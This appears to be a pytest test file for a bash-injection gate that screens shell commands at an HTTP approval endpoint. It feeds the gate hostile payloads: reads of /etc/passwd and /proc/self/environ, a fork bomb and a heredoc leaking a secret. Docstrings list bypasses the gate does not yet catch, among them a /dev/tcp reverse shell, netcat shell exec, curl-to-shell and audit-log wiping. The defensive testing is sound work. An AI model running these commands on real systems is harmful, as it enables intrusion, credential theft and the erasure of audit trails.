"""Categorical-superiority E2E matrix (Phase 5, SUB-B).

Proves the bash-injection gate intercepts attack-class payloads at the HTTP
API boundary of the Bun sidecar (``src/ash-core/bridge/sidecar.ts``), and
declares explicitly which attack classes are deferred to v2.

Constructed from EMPIRICAL probe results (``tests/e2e/_probe_results.json``).
Categorisation rules:

* Section A — payloads the gate empirically DENIES today (ok=False).
* Section B — payloads that legitimately approve (ok=True). Two-distinct-ticket
  check guards against replay regressions and constant-ticket bugs.
* Section C — payloads that empirically APPROVE today but SHOULD be denied in
  a future release. Stubs only; payload string is NEVER executed in CI
  (``@pytest.mark.skip`` + empty body).

Safety invariant (do NOT relax):
  - Section C tests have ``pass`` bodies. They never call ``httpx.post`` and
    never instantiate the deferred payload as an executable string outside a
    comment. Even if a future contributor strips the ``skip`` decorator, the
    body cannot fire the payload.
"""
from __future__ import annotations

import pytest
import httpx


SIDECAR_ACTION_CLASS = "shell.run"
SIDECAR_TARGET = "e2e-categorical-superiority"


def _post_approve(base_url: str, payload: str) -> httpx.Response:
    """Send a single /v1/approve request. Caller asserts on the response."""
    return httpx.post(
        f"{base_url}/v1/approve",
        json={
            "action_class": SIDECAR_ACTION_CLASS,
            "target": SIDECAR_TARGET,
            "payload": payload,
        },
        timeout=5.0,
    )


# ---------------------------------------------------------------------------
# Section A — Covered classes (empirically denied by today's gate)
# ---------------------------------------------------------------------------
#
# Each entry: (test_id, payload, expected_reason_substring).
# The substring is a soft-assert anchor that surfaces regressions where the
# denial reason silently changes class (e.g. "Contains command_substitution"
# downgrading to a generic "too complex" message).

COVERED_PAYLOADS: list[tuple[str, str, str]] = [
    # eval + variable expansion (post-argv semantic)
    ("eval_var", "eval $SHELL", "simple_expansion"),
    # eval + command-substitution (exec'd output flows back to eval)
    ("eval_cmdsub", "eval $(cat /etc/passwd)", "command_substitution"),
    # /proc/*/environ read — explicit rule in check-semantics
    ("proc_environ", "cat /proc/self/environ", "/proc/*/environ"),
    # Wrapper-strip bypass: timeout(1) wraps eval; semantic check must look through.
    ("wrapper_eval", "timeout 5 eval $x", "simple_expansion"),
    # test/[[ with $(cmd) array-subscript injection variant
    ("test_arr_cmdsub", '[ -n "$(id)" ] && echo bad', "too complex"),
    # jq exec via builtin system() — separately enumerated by check-semantics
    ("jq_system", "jq -n 'system(\"id\")'", "jq command contains system()"),
    # heredoc with $VAR expansion — env exfiltration vector
    ("heredoc_env", "cat <<EOF\n$SECRET\nEOF", "heredoc"),
    # Fork bomb caught incidentally via function_definition complexity floor
    ("forkbomb", ":(){ :|:& };:", "function_definition"),
]


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.parametrize(
    ("payload", "reason_substr"),
    [(p, r) for (_id, p, r) in COVERED_PAYLOADS],
    ids=[t_id for (t_id, _p, _r) in COVERED_PAYLOADS],
)
def test_covered_attack_class_is_denied(bun_sidecar, payload, reason_substr):
    """Each covered attack-class payload must be denied with a non-empty reason
    and no ticket. The denial reason must contain the expected substring so
    that the *class* of denial is stable across refactors.
    """
    r = _post_approve(bun_sidecar["base_url"], payload)
    assert r.status_code == 200, f"unexpected HTTP {r.status_code}: {r.text}"
    body = r.json()
    assert body.get("ok") is False, f"expected denial, got: {body}"
    reason = body.get("reason")
    assert isinstance(reason, str) and reason, f"missing/empty reason in: {body}"
    assert reason_substr.lower() in reason.lower(), (
        f"denial reason drifted class: expected substring {reason_substr!r}, "
        f"got reason {reason!r}"
    )
    assert not body.get("ticket"), (
        f"denied request should not issue a ticket; got: {body.get('ticket')!r}"
    )


# ---------------------------------------------------------------------------
# Section B — Baseline safe payloads (legitimately approved)
# ---------------------------------------------------------------------------

SAFE_PAYLOADS: list[tuple[str, str]] = [
    ("safe_echo", "echo hello"),
    ("safe_ls", "ls -la /tmp"),
]


@pytest.mark.e2e
@pytest.mark.parametrize(
    "payload",
    [p for (_id, p) in SAFE_PAYLOADS],
    ids=[t_id for (t_id, _p) in SAFE_PAYLOADS],
)
def test_safe_payload_is_approved_with_ticket(bun_sidecar, payload):
    """Each baseline-safe payload must approve with HTTP 200, ok=True and a
    non-empty audit ticket of the expected width."""
    r = _post_approve(bun_sidecar["base_url"], payload)
    assert r.status_code == 200, f"unexpected HTTP {r.status_code}: {r.text}"
    body = r.json()
    assert body.get("ok") is True, f"expected approval, got: {body}"
    ticket = body.get("ticket")
    assert isinstance(ticket, str) and len(ticket) >= 16, (
        f"expected ticket of length >= 16, got: {ticket!r}"
    )


@pytest.mark.e2e
def test_safe_payload_tickets_are_unique(bun_sidecar):
    """Two distinct approvals of the same payload must produce distinct
    tickets — guards against replay regressions and against any future bug
    that pins a constant ticket."""
    payload = "echo unique-ticket-probe"
    r1 = _post_approve(bun_sidecar["base_url"], payload)
    r2 = _post_approve(bun_sidecar["base_url"], payload)
    assert r1.status_code == 200 and r2.status_code == 200
    b1, b2 = r1.json(), r2.json()
    assert b1.get("ok") and b2.get("ok"), (b1, b2)
    t1, t2 = b1.get("ticket"), b2.get("ticket")
    assert isinstance(t1, str) and isinstance(t2, str)
    assert t1 != t2, f"tickets collided: {t1!r} == {t2!r}"


# ---------------------------------------------------------------------------
# Section C — Deferred attack classes (out of scope for v1)
# ---------------------------------------------------------------------------
#
# Each stub below maps to an attack class that the v1 gate does NOT catch,
# verified empirically by the probe at ``tests/e2e/_probe_results.json``.
# Bodies are intentionally ``pass``. Decorators ensure CI skips them. Even if
# the @skip is accidentally removed, the empty body cannot execute the payload.
# Payload strings appear ONLY in docstrings for traceability — never as live
# Python string literals that could be sent to the sidecar.
#
# Each test is tagged with @pytest.mark.deferred so that
# ``test_deferred_ledger.py`` can count them and compare against ``.facts``.

_DEFERRED_REASON = (
    "Unmitigated attack class — out of scope for v1: deferred,v2 "
    "(see docs/phase5-threat-model.md, .facts, and tests/e2e/_probe_results.json)"
)


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_egress_dev_tcp_denied_v2():
    """v2 SCOPE — egress / reverse shell.

    Payload class: ``bash -i >& /dev/tcp/<host>/<port> 0>&1``. Currently
    approved by the v1 gate (no egress detection). v2 must deny.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_egress_netcat_exec_denied_v2():
    """v2 SCOPE — egress via netcat -e exec.

    Payload class: ``nc -e /bin/sh <host> <port>``. Currently approved.
    v2 must deny ``nc``/``ncat``/``socat`` with -e / EXEC: arguments.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_egress_curl_pipe_to_shell_denied_v2():
    """v2 SCOPE — remote-code download-and-execute.

    Payload class: ``curl <host> | sh``. Currently approved. v2 must deny
    any pipe whose LHS is a network downloader and whose RHS is a shell
    interpreter.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_audit_log_truncate_denied_v2():
    """v2 SCOPE — audit-log tampering via truncate.

    Payload class: ``truncate -s 0 /var/log/auth.log``. Currently approved.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_audit_log_redirect_denied_v2():
    """v2 SCOPE — audit-log tampering via redirect.

    Payload class: ``echo '' > /var/log/audit/audit.log`` (or any write to
    ``/var/log/**``). Currently approved.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_audit_log_symlink_denied_v2():
    """v2 SCOPE — audit-log tampering via symlink to /dev/null.

    Payload class: ``ln -sf /dev/null /var/log/audit/audit.log``. Currently
    approved.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_header_spoofing_denied_v2():
    """v2 SCOPE — HTTP header spoofing via curl -H.

    Payload class: ``curl -H 'X-Forwarded-User: admin' http://...``. Note
    that IdentityAnchor handles this at a different layer; this stub
    records the gate-layer expectation for v2 parity.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_token_forgery_via_cmdsub_in_header_denied_v2():
    """v2 SCOPE — token exfil/forge via $(cat secret) embedded in -H value.

    Payload class: ``curl -H "Authorization: Bearer $(cat <secrets-path>)"``.
    Empirically approved today: the cmd-substitution lives inside a
    double-quoted string argument to curl, which the v1 complexity check
    accepts. v2 must follow cmd-substitution into header argument values.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_proc_self_mem_read_denied_v2():
    """v2 SCOPE — process memory dump via /proc/<pid>/mem.

    Payload class: ``cat /proc/self/mem``. The v1 gate denies
    ``/proc/*/environ`` explicitly but NOT ``/proc/*/mem``. Empirical probe
    confirms approval. v2 must extend the proc-path rule to mem/maps/syscall.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_zsh_setopt_builtin_denied_v2():
    """v2 SCOPE — zsh ``setopt`` builtin enabling SH_WORD_SPLIT bypasses.

    Payload class: ``setopt SH_WORD_SPLIT`` (and siblings: ``unsetopt``,
    ``emulate``). v1 spec mentions zsh-builtin coverage but the empirical
    probe shows ``setopt`` is approved. v2 must enumerate the zsh-specific
    word-split-toggling builtins.
    """
    pass


@pytest.mark.e2e
@pytest.mark.openclaw
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_newline_hash_hide_trick_denied_v2():
    """v2 SCOPE — newline-after-hash command hiding.

    Payload class: ``ls #<NL>echo secret`` — the comment terminator is a
    newline, exposing ``echo secret`` to the shell. v1 spec mentions this
    trick but the empirical probe shows it is approved. v2 must split on
    raw newlines before complexity-checking.
    """
    pass


@pytest.mark.e2e
@pytest.mark.deferred
@pytest.mark.skip(reason=_DEFERRED_REASON)
def test_infinite_loop_denied_v2():
    """v2 SCOPE — long-running / DoS shell loops.

    Payload class: ``while true; do echo loop; done``. Approved today.
    v2 (or a separate timebox layer) must reject unbounded loops on
    interactive shell.run actions.
    """
    pass
